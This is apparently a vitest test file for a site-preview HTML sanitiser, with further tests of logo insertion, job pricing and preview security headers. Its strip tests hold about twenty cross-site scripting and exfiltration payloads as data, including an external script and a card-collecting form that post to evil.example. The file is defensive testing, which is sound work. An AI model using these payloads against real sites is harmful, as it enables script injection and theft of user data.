// A website preview is rebuilt from an allowlist and wrapped in a CSP that loads nothing (user decision 2026-11-08): no payload survives.
import { describe, it, expect } from "vitest";
import { sanitiseHtml, cleanCss, HTML_MAX } from "@/core/engine/html";
import { scopeByRules } from "@/core/engine/work";
import { withLogo, logoSlot, servedSite, LOGO_SLOT } from "@/core/engine/site-runtime";

const PAGE = `<nav><a href="#home">Home</a> <a href="#menu">Menu</a></nav><section id="home" class="page"><h1>Nemo Shoes</h1><p>Shoes &amp; boots, made in Leeds.</p><button type="button" disabled>Shop</button></section>`;

describe("sanitiseHtml", () => {
  it("keeps the pages, their anchors and their look, inside a document that loads nothing", () => {
    const out = sanitiseHtml(`<!doctype html><html><head><title>x</title><style>.page{display:none}.page:target{display:block}</style></head><body>${PAGE}</body></html>`)!;
    expect(out.startsWith("<!doctype html><html lang=\"en\"><head><meta charset=\"utf-8\">")).toBe(true);
    expect(out).toContain(`content="default-src 'none'; img-src data:; style-src 'unsafe-inline'`);
    expect(out).toContain(".page:target{display:block}");
    expect(out).toContain(`<a href="#menu">Menu</a>`);
    expect(out).toContain("Shoes &amp; boots");
    expect(out).toContain(`<button type="button" disabled>Shop</button>`);
    expect(out).not.toContain("<title>");
  });

  it.each([
    ["script", `<script>alert(1)</script>`],
    ["script, upper case", `<SCRIPT SRC="https://evil.example/x.js"></SCRIPT>`],
    ["onerror", `<img src="data:image/png;base64,AAAA" onerror="alert(1)">`],
    ["ONCLICK", `<div ONCLICK="alert(1)">x</div>`],
    ["unquoted handler", `<p onmouseover=alert(1)>x</p>`],
    ["javascript href", `<a href="javascript:alert(1)">x</a>`],
    ["external href", `<a href="https://evil.example">x</a>`],
    ["mailto that smuggles an address", `<a href="mailto:a@b.co?subject=x&bcc=a@evil.example">x</a>`],
    ["external image", `<img src="https://evil.example/a.png">`],
    ["iframe", `<iframe src="https://evil.example"></iframe>`],
    ["object and embed", `<object data="https://evil.example/a.swf"></object><embed src="https://evil.example/a.swf">`],
    ["svg with script", `<svg><script>alert(1)</script></svg>`],
    ["css url", `<style>body{background:url('https://evil.example/a.png')}</style>`],
    ["css import", `<style>@import 'https://evil.example/a.css';</style>`],
    ["css escape", `<style>body{background:\\75rl(https://evil.example/a)}</style>`],
    ["style attribute url", `<div style="background:url(https://evil.example/a)">x</div>`],
    ["style closed early", `<style>a{}</style ><script>alert(1)</script>`],
    ["form posting out", `<form action="https://evil.example/steal" method="post"><input name="card"></form>`],
    ["meta refresh", `<meta http-equiv="refresh" content="0;url=https://evil.example">`],
    ["base", `<base href="https://evil.example/">`],
    ["link", `<link rel="stylesheet" href="https://evil.example/a.css">`],
    ["comment trick", `<!--><script>alert(1)</script>-->`],
  ])("strips %s", (_, payload) => {
    const out = sanitiseHtml(`${PAGE}${payload}`) ?? "";
    const body = out.slice(out.indexOf("<body>"));
    expect(body).not.toMatch(/<script|onerror|onclick|onmouseover|javascript:|evil\.example|<iframe|<object|<embed|<meta|<base|<link/i);
    expect(out.slice(0, out.indexOf("<body>"))).not.toMatch(/evil\.example|@import|<script/i);
  });

  it("keeps an enquiry by mail or phone, the button the site prompt asks for (QA 2026-12-03: every Enquire was dead)", () => {
    const out = sanitiseHtml(`${PAGE}<a class="k-btn" href="mailto:hello@emberoak.in?subject=Coorg%20Washed">Enquire</a><a href="tel:+91 80 4000 0000">Call</a>`) ?? "";
    expect(out).toContain(`href="mailto:hello@emberoak.in?subject=Coorg%20Washed"`);
    expect(out).toContain(`href="tel:+91 80 4000 0000"`);
  });

  it("drops a page that is too big or has nothing to show", () => {
    expect(sanitiseHtml("x".repeat(HTML_MAX + 1))).toBeNull();
    expect(sanitiseHtml("<script>alert(1)</script>")).toBeNull();
    expect(sanitiseHtml("")).toBeNull();
  });

  it("keeps a data image in CSS and drops every other url", () => {
    expect(cleanCss("a{background:url(data:image/png;base64,AAAA)}b{background:url(https://x.example)}")).toBe("a{background:url(data:image/png;base64,AAAA)}b{background:none}");
  });

  it("puts the brand's logo where the preview asked, or takes the image out when there is none", () => {
    expect(withLogo(`<img src="{{logo}}" alt="logo"><p>x</p>`, "data:image/svg+xml;base64,AAAA")).toBe(`<img src="data:image/svg+xml;base64,AAAA" alt="logo"><p>x</p>`);
    expect(withLogo(`<img src="{{logo}}" alt="logo"><p>x</p>`, null)).toBe("<p>x</p>");
    expect(withLogo(`<a class="k-nav-brand" href="#top">Ember &amp; Oak</a>`, "data:L")).toBe(`<a class="k-nav-brand" href="#top"><img src="data:L" alt="">Ember &amp; Oak</a>`);
    expect(withLogo(`<a class="k-nav-brand" href="#top"><img src="{{logo}}" alt="E"></a>`, "data:L")).toBe(`<a class="k-nav-brand" href="#top"><img src="data:L" alt="E"></a>`);
    expect(withLogo(`<a class="k-nav-brand" href="#top">Ember</a>`, null)).toBe(`<a class="k-nav-brand" href="#top">Ember</a>`);
    // the bar takes the mark alone and the name as words; the hero keeps the whole logo (rounds 3–9: the lockup was unreadable at bar size)
    const mark = { src: "data:M", name: "Ember & Oak" };
    expect(withLogo(`<a class="k-nav-brand" href="#top"><img src="{{logo}}" alt="Ember &amp; Oak"></a><span class="k-film-mark"><img src="{{logo}}" alt=""></span>`, "data:L", mark))
      .toBe(`<a class="k-nav-brand" href="#top"><img src="data:M" alt=""><span>Ember &amp; Oak</span></a><span class="k-film-mark"><img src="data:L" alt=""></span>`);
    expect(withLogo(`<a class="k-nav-brand" href="#top">Ember &amp; Oak</a>`, "data:L", mark)).toBe(`<a class="k-nav-brand" href="#top"><img src="data:M" alt="">Ember &amp; Oak</a>`);
    // a logo in a row carries its own name: the bar shows it alone, never the name twice (owner 2026-12-03)
    expect(withLogo(`<a class="k-nav-brand" href="#top"><img src="{{logo}}" alt="x">Spoke &amp; Chain</a>`, "data:L", { src: "data:R", name: "Spoke & Chain", named: true })).toBe(`<a class="k-nav-brand" href="#top"><img class="k-brand-row" src="data:R" alt="Spoke &amp; Chain"></a>`);
    expect(withLogo(`<p>Visit us at {{address}}, {{ opening_hours }}{{???}}.</p>`, null)).toBe("<p>Visit us at your address, your opening hours.</p>");
  });
  it("keeps the logo slot through the sanitiser for the serve, and the serve puts back a baked logo's place only when there is a logo now (owner 2026-12-03)", () => {
    expect(logoSlot(`<img src="{{ logo }}" alt=""><p>{{address}}</p>`)).toBe(`<img src="${LOGO_SLOT}" alt=""><p>your address</p>`);
    expect(sanitiseHtml(`<main><h1>Hi</h1>${logoSlot(`<img src="{{logo}}" alt="">`)}<p>x</p></main>`)).toContain(LOGO_SLOT);
    const baked = `<a class="k-nav-brand" href="#top"><img class="k-brand-row" src="data:image/svg+xml;base64,T0xE" alt="Old"></a><span class="k-film-mark k-photo"><img src="data:image/svg+xml;base64,UEhP" alt=""></span>`;
    const now = { logo: "data:image/svg+xml;base64,TkVX", mark: { src: "data:image/svg+xml;base64,TUFSSw==", named: false }, name: "Ember" };
    expect(servedSite(baked, now, { still: true })).toBe(`<a class="k-nav-brand" href="#top"><img src="data:image/svg+xml;base64,TUFSSw==" alt=""><span>Ember</span></a><span class="k-film-mark k-photo"><img src="data:image/svg+xml;base64,UEhP" alt=""></span>`);
    expect(servedSite(baked, null, { still: true })).toBe(baked);
  });
});

describe("the free check by the rules", () => {
  it("prices a drawing or a preview large, a long written piece standard, a short one small", () => {
    expect(scopeByRules({ title: "Shop website", what: null, criteria: [], form: "site" })).toMatchObject({ can: true, size: "large" });
    expect(scopeByRules({ title: "Logo", what: "A logo concept", criteria: [], form: "visual" })).toMatchObject({ size: "large", delivers: expect.stringMatching(/^A logo concept: colour and black-and-white SVG/) });
    expect(scopeByRules({ title: "Market research report", what: null, criteria: [], form: "text" })).toMatchObject({ size: "standard" });
    expect(scopeByRules({ title: "Launch note", what: null, criteria: ["One"], form: "text" })).toMatchObject({ size: "small" });
  });
});

describe("the preview's own address (QA 2026-11-08)", () => {
  it("goes out under its own sandboxed policy, and the app may frame only itself and Stripe", async () => {
    const { NextRequest } = await import("next/server");
    const { proxy, contentSecurityPolicy } = await import("@/proxy");
    const { PREVIEW_CSP, PREVIEW_PATH } = await import("@/core/engine/html");
    const path = "/studio/01a1b902-0000-7000-8000-000000000001/ai/01a1b903-0000-7000-8000-000000000002/preview";
    expect(PREVIEW_PATH.test(path)).toBe(true);
    expect(PREVIEW_PATH.test(`${path}/x`)).toBe(false);
    expect(proxy(new NextRequest(`http://localhost${path}`, { headers: { cookie: "pantara.session=x" } })).headers.get("content-security-policy")).toBe(PREVIEW_CSP);
    expect(PREVIEW_CSP).toMatch(/default-src 'none'.*sandbox allow-scripts allow-top-navigation-to-custom-protocols allow-top-navigation-by-user-activation; frame-ancestors 'self'/);
    expect(contentSecurityPolicy("n")).toContain("frame-src 'self' https://js.stripe.com");
    expect(proxy(new NextRequest("http://localhost/studio", { headers: { cookie: "pantara.session=x" } })).headers.get("content-security-policy")).toContain("frame-ancestors 'none'");
  });
});

describe("the preview's frame headers (QA 2026-11-08)", () => {
  it("lets the app frame the preview's own address, and nothing else", async () => {
    const config = (await import("../../../../next.config")).default;
    const all = await config.headers!();
    // Next's path forms: "/(.*)" and ":name*" (any depth, as /card-bg/:path*) match anything below; ":name" one segment
    const xfo = (path: string) => all.filter((e) => new RegExp(`^${e.source.replace("/(.*)", "/.*").replace(/:\w+\*/g, ".*").replace(/:\w+/g, "[^/]+")}$`).test(path)).flatMap((e) => e.headers).filter((h) => h.key === "X-Frame-Options").at(-1)?.value;
    expect(xfo("/studio/a/ai/b/preview")).toBe("SAMEORIGIN");
    expect(xfo("/studio/a/ai/b")).toBe("DENY");
    expect(xfo("/market")).toBe("DENY");
  });
});
